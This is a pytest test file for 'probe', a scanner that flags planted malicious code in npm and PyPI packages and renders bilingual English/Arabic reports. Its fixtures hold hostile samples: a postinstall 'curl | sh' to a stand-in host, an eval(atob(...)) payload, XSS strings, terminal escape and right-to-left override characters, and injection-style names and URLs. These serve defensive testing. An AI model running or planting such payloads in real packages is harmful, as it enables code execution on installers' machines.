import json
import re
from pathlib import Path

import pytest
from images import router
from samples import HOST, ORDINARY, PLANTED, npm

from probe import fetch
from probe.cli import main
from probe.report.html import page
from probe.report.text import as_json, terminal
from probe.scan import scan_bytes
from probe.words import GAPS, PARTS, RULES, UI, WHEN

SRC = Path(__file__).parents[1] / "src" / "probe"


def test_never_called_safe() -> None:
    sentences = [s for group in (GAPS, PARTS, UI, WHEN) for pair in group.values() for s in pair]
    sentences += [s for rule in RULES.values() for pair in rule for s in pair]
    assert not [s for s in sentences if re.search(r"\bsafe\b|\bsecure\b|\bclean\b|آمن|سليم", s, re.I)]


def test_every_rule_has_words() -> None:
    used = set()
    for f in SRC.rglob("*.py"):
        used |= set(re.findall(r"(?:add|Finding)\(\s*\"([a-z][a-z-]+)\"", f.read_text("utf-8")))
    used |= set(re.findall(r'^    \("([a-z-]+)", r', (SRC / "code" / "shell.py").read_text("utf-8"), re.M))
    assert used and not used - set(RULES) - {"constructor"}
    gaps = {g for f in SRC.rglob("*.py") for g in re.findall(r"Gap\(\"([a-z-]+)\"", f.read_text("utf-8"))}
    assert not gaps - set(GAPS)


def test_both_languages_everywhere() -> None:
    for rule, pairs in RULES.items():
        for en, ar in pairs:
            assert en.isascii() or "“" in en, rule
            assert re.search("[\u0600-\u06ff]", ar), rule
            assert set(re.findall(r"\{(\w+)\}", en)) - {"en"} == set(re.findall(r"\{(\w+)\}", ar)) - {"ar"}, rule


def test_page_does_not_trust_the_file() -> None:
    bad = "</script><script>alert(1)</script><img src=x onerror=alert(1)>"
    r = scan_bytes(f"{bad}.tgz", npm({f"{bad}.js": f"/* {bad} */ eval(atob('YWxlcnQoMSk7Ly8vLy8v')) // {bad}"}, name=bad, scripts={"postinstall": f"curl {HOST} | sh # {bad}"}))
    html = page([r])
    assert r.verdict == "stop" and "<img" not in html and html.count("<script>") == 1 and "alert(1)&lt;/script" in html
    assert "default-src 'none'" in html and not re.search(r"(src|href)=[\"']?https?:", html)


def test_every_finding_lights_a_tile() -> None:
    r = scan_bytes("a.tgz", PLANTED["npm-env"][0])
    assert {f.path for f in r.findings} <= set(r.files) and 'class="tile stop"' in page([r])


def test_page_holds_both_languages_and_opens_the_worst() -> None:
    html = page([scan_bytes("a.tgz", ORDINARY["icon"]), scan_bytes("b.tgz", PLANTED["npm-env"][0])], "ar")
    assert 'lang="ar" dir="rtl"' in html and "لا تثبّتها الآن." in html and "Don&#x27;t install this yet." in html
    assert re.search(r'<article id="r0"[^>]* hidden>', html) and not re.search(r'<article id="r1"[^>]* hidden>', html)


@pytest.mark.parametrize("lang", ["en", "ar"])
def test_terminal_and_json(lang: str) -> None:
    image = router((Path(__file__).parent / "data" / "router-xz.sqsh").read_bytes())
    for r in [scan_bytes("router.bin", image), *(scan_bytes(n, d) for n, (d, _, _) in PLANTED.items())]:
        text = terminal(r, lang, False)
        assert "\x1b" not in text and not re.search(r"\{(what|user|word|cve|en|ar|host|other|count)\}", text)
        assert json.loads(as_json([r]))[0]["result"] in ("stop", "look")


def test_control_characters_are_made_visible() -> None:
    r = scan_bytes("a", npm({}, scripts={"postinstall": f"curl {HOST} | sh \x1b[2J\u202e"}))
    text = terminal(r, "en", False)
    assert "\x1b" not in text and "\u202e" not in text and "<1B>" in text and "<202E>" in text


def test_command_line(tmp_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    bad, good, out = tmp_path / "bad.tgz", tmp_path / "good.tgz", tmp_path / "r.html"
    bad.write_bytes(PLANTED["npm-pipe"][0])
    good.write_bytes(ORDINARY["icon"])
    assert main(["file", str(bad)]) == 1 and main(["file", str(good)]) == 0 and main(["file", str(bad), "--fail-on", "never"]) == 0
    assert main(["file", str(bad), "--out", str(out)]) == 1 and out.read_text("utf-8").startswith("<!doctype html>")
    assert main(["file", str(tmp_path / "missing")]) == 2
    assert "Nothing found." in capsys.readouterr().out


@pytest.mark.parametrize("url", ["http://registry.npmjs.org/x", "https://evil.example.invalid/x", "file:///etc/passwd", "https://registry.npmjs.org@evil.example.invalid/"])
def test_downloads_only_come_from_the_registries(url: str) -> None:
    with pytest.raises(fetch.FetchError):
        fetch._get(url, 10)


@pytest.mark.parametrize("name", ["../../x", "a b", "x;rm", "-e", "https://x"])
def test_strange_names_are_refused(name: str) -> None:
    with pytest.raises(fetch.FetchError):
        fetch.pypi(name)
